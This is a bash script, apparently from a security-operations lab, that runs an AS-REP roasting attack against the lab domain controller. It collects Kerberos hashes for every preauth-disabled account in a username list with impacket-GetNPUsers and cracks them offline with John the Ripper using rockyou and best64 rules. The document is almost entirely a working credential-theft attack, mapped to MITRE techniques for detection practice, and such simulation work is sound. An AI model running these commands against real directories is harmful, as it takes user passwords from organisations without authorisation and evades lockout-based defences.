#!/bin/bash
# Phase 4 step 2 — user validation + AS-REP roasting from KALI01, no credentials needed.
#   T1589.002 Gather Victim Identity: Email Addresses/usernames (OSINT name list)
#   T1558.004 Steal or Forge Kerberos Tickets: AS-REP Roasting
# Accounts with "Do not require Kerberos preauthentication" give an AS-REP encrypted with
# their password hash to anyone who asks. The attacker cracks it offline: no lockout, no 4625.
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/02-asrep-roast.sh
set -u
cd /home/kali
[ -f /usr/share/wordlists/rockyou.txt ] || gunzip -k /usr/share/wordlists/rockyou.txt.gz
echo "== start $(date -u +%FT%TZ)"
echo "== AS-REQ without preauth for every name in users.txt (soclab.internal / DC01)"
impacket-GetNPUsers soclab.internal/ -dc-ip 10.10.10.10 -usersfile users.txt -no-pass \
    -format hashcat -outputfile asrep.hashes 2>&1 | grep -vE "^Impacket|^$" | sort | uniq -c | sort -rn | head -8
echo "== roastable accounts:"
cut -d'$' -f4 asrep.hashes | cut -d@ -f1 | sort -u
echo "== offline crack (john, rockyou then rockyou+best64, 5 min each)"
# hashcat needs OpenCL (none in this VM); John runs on CPU. </dev/null: do not eat the rest of this script from stdin
timeout 300 john --session=asrep --format=krb5asrep --wordlist=/usr/share/wordlists/rockyou.txt asrep.hashes </dev/null >/dev/null 2>&1
timeout 300 john --session=asrep --format=krb5asrep --wordlist=/usr/share/wordlists/rockyou.txt --rules=best64 asrep.hashes </dev/null >/dev/null 2>&1
john --show --format=krb5asrep asrep.hashes </dev/null | sed -E "s/:(..)[^:]*$/:\1******/"
echo "== end $(date -u +%FT%TZ)"
